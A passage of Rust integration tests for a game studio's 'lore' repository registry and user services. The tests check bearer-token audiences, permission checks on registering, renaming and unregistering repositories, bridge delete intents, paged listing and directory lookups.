    svc.register(client(BRIDGE), id.to_vec(), "alpha".into()).await.unwrap();
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&id), "p1".into(), true)]);
    assert_eq!(granted(&pool, &id).await, Some(true));
    assert!(!intent_left(&pool, &id, CREATE_INTENT).await);
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_REGISTERED, "alpha", "p1")]);
}

#[tokio::test]
async fn the_bridge_with_a_delete_intent_unregisters_as_the_player() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let id = inserted.fresh().await;
    insert_row(&inserted, &id).await;
    fake.holds_on("p1", &id, &[OWNER_ACTION]);
    intend(&pool, &id, DELETE_INTENT, "p1", None, 10).await;

    svc.unregister(client(BRIDGE), id.to_vec()).await.unwrap();
    assert_eq!(stored_name(&pool, &id).await, None);
    assert!(!intent_left(&pool, &id, DELETE_INTENT).await, "the intent goes with the row");
    assert_eq!(changes(&pool, &id).await, vec![change(loreevents::CHANGE_UNREGISTERED, "repo", "p1")]);
}

/// The bridge's global role holds `owner`: a player whose `owner` was revoked after the op wrote
/// the intent is refused because the player is checked, not the bridge, and once the intent has
/// expired the bridge is refused as itself.
#[tokio::test]
async fn a_delete_intent_of_a_player_without_owner_is_refused() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let id = inserted.fresh().await;
    insert_row(&inserted, &id).await;
    intend(&pool, &id, DELETE_INTENT, "p1", None, 10).await;

    let refused = svc.unregister(client(BRIDGE), id.to_vec()).await;
    assert_error(refused, Status::Forbidden, MAY_NOT_UNREGISTER);
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("repo"));
    assert!(fake.drops().is_empty());

    sqlx::query("UPDATE lore.repository_intents SET expires_at = now() - interval '1 minute' WHERE repository_id = $1")
        .bind(&id[..])
        .execute(&pool)
        .await
        .unwrap();
    let late = svc.unregister(client(BRIDGE), id.to_vec()).await;
    assert_error(late, Status::Forbidden, MAY_NOT_UNREGISTER);
    assert_eq!(stored_name(&pool, &id).await.as_deref(), Some("repo"), "an expired intent deletes nothing");
    assert!(fake.drops().is_empty());
    assert!(changes(&pool, &id).await.is_empty());
}

/// The bridge never unregisters as itself, though its global role holds `owner`: without a
/// delete intent it is Forbidden on a granted row, a pending row and an unregistered id alike.
#[tokio::test]
async fn the_bridge_without_a_delete_intent_may_not_unregister() {
    let Some((pool, fake, svc)) = bridged().await else { return };
    let inserted = Inserted::new(&pool);
    let (row, pending, gone) = (inserted.fresh().await, inserted.fresh().await, inserted.fresh().await);
    insert_row(&inserted, &row).await;
    insert_pending(&inserted, &pending, "p1").await;
    intend(&pool, &row, CREATE_INTENT, "p1", Some("repo"), 10).await;
    for id in [row, pending, gone] {
        let refused = svc.unregister(client(BRIDGE), id.to_vec()).await;
        assert_error(refused, Status::Forbidden, MAY_NOT_UNREGISTER);
    }
    assert_eq!(stored_name(&pool, &row).await.as_deref(), Some("repo"));
    assert_eq!(granted(&pool, &pending).await, Some(false));
    assert!(fake.drops().is_empty());
    assert!(fake.calls().is_empty(), "refused before authz is asked");
    assert!(changes(&pool, &row).await.is_empty());
}

// lore.user.v1.

use accountsapi::SubjectKind;
use grpc::{NO_QUERY, NO_TOKEN, REFUSED_TOKEN};
use lore_wire::lore::user::v1::{
    repository_registry_service_client::RepositoryRegistryServiceClient, user_find_request::Query,
    user_service_client::UserServiceClient, RepositoryListRequest, RepositoryRegisterRequest, RepositoryRenameRequest,
    RepositoryUnregisterRequest, User, UserFindRequest, UserGetRequest,
};
use tonic::Code;

/// A Lore CLI login token for player `p1`, which carries the login audience.
const LOGIN_P1: &str = "login-p1";
/// An exchanged token for player `p1`, which carries the resource server's audience.
const EXCHANGED_P1: &str = "exchanged-p1";
/// A login token for player `p2`.
const LOGIN_P2: &str = "login-p2";
/// A service token for client `ci`, which carries the resource server's audience.
const SERVICE_CI: &str = "service-ci";
/// A game API token for player `p1`, whose audience lore never accepts.
const SWAROG_P1: &str = "swarog-p1";

/// A `TokenVerifier` answering each known token with its subject when the asked audiences hold
/// the token's audience, else `Ok(None)`; `fails` set, it answers that instead. It records the
/// audiences of every call.
struct FakeVerifier {
    fails: Mutex<Option<Error>>,
    asked: Mutex<Vec<Vec<String>>>,
}

impl FakeVerifier {
    fn new() -> Arc<FakeVerifier> {
        Arc::new(FakeVerifier {
            fails: Mutex::new(None),
            asked: Mutex::new(Vec::new()),
        })
    }

    fn asked(&self) -> Vec<Vec<String>> {
        self.asked.lock().unwrap().clone()
    }
}

#[async_trait]
impl TokenVerifier for FakeVerifier {
    async fn verify_access_token(&self, token: String, audiences: Vec<String>) -> Result<Option<VerifiedSubject>, Error> {
        self.asked.lock().unwrap().push(audiences.clone());
        if let Some(e) = self.fails.lock().unwrap().clone() {
            return Err(e);
        }
        let (audience, kind, id) = match token.as_str() {
            LOGIN_P1 => (LOGIN_AUDIENCE, SubjectKind::Player, "p1"),
            EXCHANGED_P1 => (AUDIENCE, SubjectKind::Player, "p1"),
            LOGIN_P2 => (LOGIN_AUDIENCE, SubjectKind::Player, "p2"),
            SERVICE_CI => (AUDIENCE, SubjectKind::Client, "ci"),
            SWAROG_P1 => (accountsapi::SWAROG_AUDIENCE, SubjectKind::Player, "p1"),
            _ => return Ok(None),
        };
        let accepted = audiences.iter().any(|accepted| accepted == audience);
        Ok(accepted.then(|| VerifiedSubject { kind, id: id.into() }))
    }
}

/// A `Directory` over two players, refusing more than `MAX_LOOKUP_IDS` ids as accounts does;
/// `fails` set, it answers that instead. It counts its calls.
struct FakeDirectory {
    fails: Mutex<Option<Error>>,
    calls: Mutex<usize>,
}

impl FakeDirectory {
    fn new() -> Arc<FakeDirectory> {
        Arc::new(FakeDirectory {
            fails: Mutex::new(None),
            calls: Mutex::new(0),
        })
    }

    fn calls(&self) -> usize {
        *self.calls.lock().unwrap()
    }

    fn answer(&self) -> Result<Vec<PlayerSummary>, Error> {
        *self.calls.lock().unwrap() += 1;
        if let Some(e) = self.fails.lock().unwrap().clone() {
            return Err(e);
        }
        let summary = |id: &str, name: &str| PlayerSummary {
            player_id: id.into(),
            display_name: name.into(),
            handle: format!("{name}#1234"),
            online_until: String::new(),
        };
        Ok(vec![summary("p1", "Ada"), summary("p2", "Bob")])
    }
}

#[async_trait]
impl Directory for FakeDirectory {
    async fn players_by_id(&self, ids: Vec<String>) -> Result<Vec<PlayerSummary>, Error> {
        let players = self.answer()?;
        if ids.len() > accountsapi::MAX_LOOKUP_IDS {
            return Err(Error::invalid("too many ids"));
        }
        Ok(players.into_iter().filter(|player| ids.contains(&player.player_id)).collect())
    }

    async fn find_by_handle(&self, handle: String) -> Result<Option<PlayerSummary>, Error> {
        Ok(self.answer()?.into_iter().find(|player| player.handle == handle))
    }
}

/// The routes `grpc::router` serves over `svc` and the fakes, accepting the login and the
/// resource server's audiences.
fn grpc_router(svc: Service, verifier: Arc<FakeVerifier>, directory: Arc<FakeDirectory>) -> axum::Router {
    let audiences = vec![LOGIN_AUDIENCE.into(), AUDIENCE.into()];
    grpc::router(grpc::Api::new(Arc::new(svc), verifier, directory, audiences))
}

/// A registry whose authz is never asked, for the RPCs that fail before it.
fn idle_registry() -> Service {
    Service::new(lazy_pool(), Arc::new(bus::Bus::new()), Arc::new(Unused), Arc::new(Unused))
}

/// `message` with `authorization: <value>`, or none.
fn authorized<T>(message: T, value: Option<&str>) -> tonic::Request<T> {
    let mut request = tonic::Request::new(message);
    if let Some(value) = value {
        request.metadata_mut().insert("authorization", value.parse().unwrap());
    }
    request
}

/// `message` with `token` as its bearer token.
fn bearing<T>(message: T, token: &str) -> tonic::Request<T> {
    authorized(message, Some(&format!("Bearer {token}")))
}

fn users(router: &axum::Router) -> UserServiceClient<axum::Router> {
    UserServiceClient::new(router.clone())
}

fn repositories(router: &axum::Router) -> RepositoryRegistryServiceClient<axum::Router> {
    RepositoryRegistryServiceClient::new(router.clone())
}

#[track_caller]
fn assert_code<T: std::fmt::Debug>(result: Result<T, tonic::Status>, code: Code, msg: &str) {
    let status = result.expect_err("an error status");
    assert_eq!((status.code(), status.message()), (code, msg), "{status:?}");
}

/// Every RPC's answer to `authorization` `value`, as codes, each `Ok` mapped to `Code::Ok`.
async fn codes(router: &axum::Router, value: Option<&str>) -> Vec<(Code, String)> {
    let code = |result: Result<(), tonic::Status>| match result {
        Ok(()) => (Code::Ok, String::new()),
        Err(status) => (status.code(), status.message().to_string()),
    };
    let get = UserGetRequest {
        partition: Default::default(),
        id: vec!["p1".into()],
    };
    let find = UserFindRequest {
        partition: Default::default(),
        query: Some(Query::Username("Ada#1234".into())),
    };
    let id = vec![7; 16];
    let register = RepositoryRegisterRequest {
        id: id.clone().into(),
        name: "alpha".into(),
    };
    vec![
        code(users(router).user_get(authorized(get, value)).await.map(drop)),
        code(users(router).user_find(authorized(find, value)).await.map(drop)),
        code(repositories(router).repository_list(authorized(RepositoryListRequest {}, value)).await.map(drop)),
        code(repositories(router).repository_register(authorized(register, value)).await.map(drop)),
        code(
            repositories(router)
                .repository_unregister(authorized(RepositoryUnregisterRequest { id: id.clone().into() }, value))
                .await
                .map(drop),
        ),
        code(
            repositories(router)
                .repository_rename(authorized(RepositoryRenameRequest { id: id.into(), name: "beta".into() }, value))
                .await
                .map(drop),
        ),
    ]
}

#[tokio::test]
async fn every_rpc_without_an_accepted_token_is_unauthenticated() {
    let (verifier, directory) = (FakeVerifier::new(), FakeDirectory::new());
    let router = grpc_router(idle_registry(), verifier.clone(), directory.clone());
    for value in [None, Some(""), Some("Bearer"), Some("Bearer "), Some("Basic login-p1"), Some("login-p1")] {
        let expected = vec![(Code::Unauthenticated, NO_TOKEN.to_string()); 6];
        assert_eq!(codes(&router, value).await, expected, "{value:?}");
    }
    assert!(verifier.asked().is_empty(), "no usable token reaches the verifier");
    for token in ["unknown", SWAROG_P1] {
        let expected = vec![(Code::Unauthenticated, REFUSED_TOKEN.to_string()); 6];
        assert_eq!(codes(&router, Some(&format!("Bearer {token}"))).await, expected, "{token}");
    }
    let accepted = vec![LOGIN_AUDIENCE.to_string(), AUDIENCE.to_string()];
    assert_eq!(verifier.asked(), vec![accepted; 12], "both audiences asked, never the Swarog one");
    assert_eq!(directory.calls(), 0);

    let get = UserGetRequest {
        partition: Default::default(),
        id: vec!["p1".into()],
    };
    let found = users(&router).user_get(authorized(get, Some("bearer  login-p1 "))).await;
    assert_eq!(found.unwrap().into_inner().user.len(), 1, "the scheme in any case, the token trimmed");

    *verifier.fails.lock().unwrap() = Some(Error::unavailable("accounts unreachable"));
    let expected = vec![(Code::Unavailable, "accounts unreachable".to_string()); 6];
    assert_eq!(codes(&router, Some("Bearer login-p1")).await, expected);
    *verifier.fails.lock().unwrap() = Some(Error::invalid("audiences must name 1 to MAX_VERIFY_AUDIENCES resource servers"));
    let expected = vec![(Code::Internal, "lore: token verification failed".to_string()); 6];
    assert_eq!(codes(&router, Some("Bearer login-p1")).await, expected, "lore's request gone wrong is not the caller's");
}

#[tokio::test]
async fn no_accepted_audience_accepts_no_token() {
    let verifier = FakeVerifier::new();
    let api = grpc::Api::new(Arc::new(idle_registry()), verifier.clone(), FakeDirectory::new(), Vec::new());
    let router = grpc::router(api);
    let expected = vec![(Code::Unauthenticated, REFUSED_TOKEN.to_string()); 6];
    assert_eq!(codes(&router, Some("Bearer login-p1")).await, expected);
    assert!(verifier.asked().is_empty(), "the verifier is never asked with no audience");
}

/// `init` mounts both services with accounts' verifier and directory, accepting the login
/// audience and, when lore declares a resource server, its audience.
#[tokio::test]
async fn init_mounts_lore_user_v1_for_the_configured_audiences() {
    let get = || UserGetRequest {
        partition: Default::default(),
        id: vec!["p1".into()],
    };
    let both = env(&[(LOGIN_AUDIENCE_VAR, LOGIN_AUDIENCE), (AUDIENCE_VAR, AUDIENCE), (RESOURCE_TEMPLATE_VAR, TEMPLATE)]);
    for (vars, audiences) in [(both, vec![LOGIN_AUDIENCE, AUDIENCE]), (login_env(), vec![LOGIN_AUDIENCE])] {
        let (verifier, directory) = (FakeVerifier::new(), FakeDirectory::new());
        let (ctx, _module) = try_wired_with(FakeCatalog::new([]), vars, verifier.clone(), directory.clone()).unwrap();
        let router = ctx.take_router();
        let found = users(&router).user_get(bearing(get(), LOGIN_P1)).await.unwrap().into_inner().user;
        assert_eq!(found.len(), 1, "{audiences:?}");
        let exchanged = users(&router).user_get(bearing(get(), EXCHANGED_P1)).await;
        if audiences.len() == 2 {
            exchanged.unwrap();
        } else {
            assert_code(exchanged, Code::Unauthenticated, REFUSED_TOKEN);
        }
        let audiences: Vec<String> = audiences.into_iter().map(String::from).collect();
        assert_eq!(verifier.asked(), vec![audiences.clone(), audiences], "accounts' verifier, asked by init's audiences");
        assert!(directory.calls() >= 1, "accounts' directory answered");
    }
}

#[tokio::test]
async fn the_registry_rpcs_answer_for_a_login_an_exchanged_and_a_service_token() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let router = grpc_router(svc, FakeVerifier::new(), FakeDirectory::new());
    let register = |id: &RepositoryId, name: &str, token: &str| {
        let request = RepositoryRegisterRequest {
            id: id.to_vec().into(),
            name: name.into(),
        };
        let router = router.clone();
        let request = bearing(request, token);
        async move { repositories(&router).repository_register(request).await.map(drop) }
    };
    let unregister = |id: Vec<u8>, token: &str| {
        let request = bearing(RepositoryUnregisterRequest { id: id.into() }, token);
        let router = router.clone();
        async move { repositories(&router).repository_unregister(request).await.map(drop) }
    };
    let rename = |id: &RepositoryId, name: &str, token: &str| {
        let request = RepositoryRenameRequest {
            id: id.to_vec().into(),
            name: name.into(),
        };
        let router = router.clone();
        let request = bearing(request, token);
        async move { repositories(&router).repository_rename(request).await.map(drop) }
    };
    let (a, b, unknown) = (inserted.fresh().await, inserted.fresh().await, inserted.fresh().await);

    assert_code(register(&a, "alpha", LOGIN_P1).await, Code::PermissionDenied, MAY_NOT_REGISTER);
    fake.holds_globally("p1", &[CREATE_REPO]);
    fake.holds_globally("client ci", &[CREATE_REPO]);
    register(&a, "alpha", LOGIN_P1).await.unwrap();
    register(&a, "alpha", EXCHANGED_P1).await.unwrap();
    assert_eq!(fake.grants(), vec![Call::GrantCreator(to_hex(&a), "p1".into(), true)], "one caller, one grant");
    assert_code(register(&a, "beta", LOGIN_P1).await, Code::AlreadyExists, REGISTERED_ELSEWHERE);
    register(&b, "beta", SERVICE_CI).await.unwrap();
    assert!(fake.grants().contains(&Call::GrantCreator(to_hex(&b), "client ci".into(), true)), "the client is the creator");
    assert_code(unregister(vec![7; 15], LOGIN_P1).await, Code::InvalidArgument, MALFORMED_ID);

    assert_code(rename(&a, "gamma", LOGIN_P2).await, Code::PermissionDenied, MAY_NOT_RENAME);
    assert_code(rename(&a, "", EXCHANGED_P1).await, Code::InvalidArgument, MALFORMED_NAME);
    rename(&a, "gamma", EXCHANGED_P1).await.unwrap();
    assert_eq!(stored_name(&pool, &a).await.as_deref(), Some("gamma"));

    assert_code(unregister(a.to_vec(), LOGIN_P2).await, Code::PermissionDenied, MAY_NOT_UNREGISTER);
    unregister(a.to_vec(), EXCHANGED_P1).await.unwrap();
    assert_eq!(stored_name(&pool, &a).await, None);
    let drops = fake.drops().len();
    unregister(unknown.to_vec(), LOGIN_P2).await.unwrap();
    assert_eq!(fake.drops().len(), drops, "an unknown id is Ok and drops nothing");
    fake.holds_on("client ci", &unknown, &["owner"]);
    assert_code(rename(&unknown, "delta", SERVICE_CI).await, Code::NotFound, UNKNOWN_REPOSITORY);
    unregister(b.to_vec(), SERVICE_CI).await.unwrap();
    assert_eq!(stored_name(&pool, &b).await, None);

    fake.down.store(true, Ordering::SeqCst);
    let c = inserted.fresh().await;
    assert_code(register(&c, "gamma", LOGIN_P1).await, Code::Unavailable, "authz unreachable");
    assert_code(unregister(c.to_vec(), SERVICE_CI).await, Code::Unavailable, "authz unreachable");
    assert_code(rename(&b, "delta", SERVICE_CI).await, Code::Unavailable, "authz unreachable");
}

/// The repositories a `RepositoryList` with `token` streams, or the status that ended it.
async fn list_all(router: &axum::Router, token: &str) -> Result<Vec<(Vec<u8>, Vec<String>)>, tonic::Status> {
    let mut stream = repositories(router).repository_list(bearing(RepositoryListRequest {}, token)).await?.into_inner();
    let mut listed = Vec::new();
    while let Some(message) = stream.message().await? {
        listed.push((message.id.to_vec(), message.permission));
    }
    Ok(listed)
}

#[tokio::test]
async fn repository_list_streams_every_page_to_each_caller() {
    let Some((pool, fake, svc)) = registry(None).await else { return };
    let inserted = Inserted::new(&pool);
    let router = grpc_router(svc, FakeVerifier::new(), FakeDirectory::new());
    let count = MAX_PAGE_LIMIT as usize + 50;
    let mut ids = Vec::with_capacity(count);
    for _ in 0..count {
        let id = inserted.fresh().await;
        insert_row(&inserted, &id).await;
        fake.holds_on("p1", &id, &["read", "owner"]);
        fake.holds_on("client ci", &id, &["read"]);
        ids.push(id);
    }
    *fake.only.lock().unwrap() = ids.iter().map(|id| to_hex(id)).collect();

    for (token, held) in [(LOGIN_P1, names(&["read", "owner"])), (EXCHANGED_P1, names(&["read", "owner"])), (SERVICE_CI, names(&["read"]))] {
        let listed = list_all(&router, token).await.unwrap();
        let expected: Vec<(Vec<u8>, Vec<String>)> = ids.iter().map(|id| (id.to_vec(), held.clone())).collect();
        assert_eq!(listed, expected, "{token}: every page, in order");
    }
    let pages: Vec<Call> = fake.calls().into_iter().filter(|call| matches!(call, Call::ResourcesFor(..))).collect();
    let one_list = [
        Call::ResourcesFor(None, MAX_PAGE_LIMIT),
        Call::ResourcesFor(Some(MAX_PAGE_LIMIT.to_string()), MAX_PAGE_LIMIT),
    ];
    let three_lists: Vec<Call> = one_list.iter().cycle().take(6).cloned().collect();
    assert_eq!(pages, three_lists, "two pages per list");

    *fake.page_fails.lock().unwrap() = Some(Error::unavailable("authz unreachable"));
    let mut stream = repositories(&router)
        .repository_list(bearing(RepositoryListRequest {}, LOGIN_P1))
        .await
        .unwrap()
        .into_inner();
    for _ in 0..MAX_PAGE_LIMIT {
        stream.message().await.unwrap().expect("the first page");
    }
    assert_code(stream.message().await, Code::Unavailable, "authz unreachable");

    fake.down.store(true, Ordering::SeqCst);
    assert_code(list_all(&router, LOGIN_P1).await, Code::Unavailable, "authz unreachable");
}

#[tokio::test]
async fn user_get_and_user_find_answer_from_the_directory() {
    let directory = FakeDirectory::new();
    let router = grpc_router(idle_registry(), FakeVerifier::new(), directory.clone());
    let get = |ids: Vec<String>| UserGetRequest {
        partition: Default::default(),
        id: ids,
    };
    let find = |query: Option<Query>| UserFindRequest {
        partition: Default::default(),
        query,
    };
    let ada = User {
        id: "p1".into(),
        display_name: "Ada".into(),
        username: "Ada#1234".into(),
    };
    for token in [LOGIN_P1, EXCHANGED_P1, SERVICE_CI] {
        let found = users(&router).user_get(bearing(get(vec!["p1".into(), "gone".into()]), token)).await.unwrap();
        assert_eq!(found.into_inner().user, vec![ada.clone()], "{token}: an unknown id is left out");
        let found = users(&router).user_find(bearing(find(Some(Query::Username("Ada#1234".into()))), token)).await.unwrap();
        assert_eq!(found.into_inner().user, vec![ada.clone()], "{token}: the handle is the username");
    }
    let calls = directory.calls();
    let none = users(&router).user_get(bearing(get(Vec::new()), LOGIN_P1)).await.unwrap();
    assert!(none.into_inner().user.is_empty());
    let by_name = users(&router).user_find(bearing(find(Some(Query::DisplayName("Ada".into()))), LOGIN_P1)).await.unwrap();
    assert!(by_name.into_inner().user.is_empty(), "a display name finds nobody");
    assert_eq!(directory.calls(), calls, "neither asks the directory");
    let missing = users(&router).user_find(bearing(find(Some(Query::Username("Eve#1".into()))), LOGIN_P1)).await.unwrap();
    assert!(missing.into_inner().user.is_empty());
    assert_code(users(&router).user_find(bearing(find(None), LOGIN_P1)).await, Code::InvalidArgument, NO_QUERY);

    let too_many = (0..=accountsapi::MAX_LOOKUP_IDS).map(|i| i.to_string()).collect();
    assert_code(users(&router).user_get(bearing(get(too_many), LOGIN_P1)).await, Code::InvalidArgument, "too many ids");
    *directory.fails.lock().unwrap() = Some(Error::unavailable("accounts unreachable"));
    let found = users(&router).user_get(bearing(get(vec!["p1".into()]), LOGIN_P1)).await;
    assert_code(found, Code::Unavailable, "accounts unreachable");
    let found = users(&router).user_find(bearing(find(Some(Query::Username("Ada#1234".into()))), LOGIN_P1)).await;
    assert_code(found, Code::Unavailable, "accounts unreachable");
}

mod admin;
mod bridge_config;
mod default_role;
mod event_log;
mod fake_lore;
mod leader;
mod locks;
mod lore_client;
mod members;
mod player;
mod prune;
mod reconcile;
mod revisions;
mod streams;
mod token_cache;
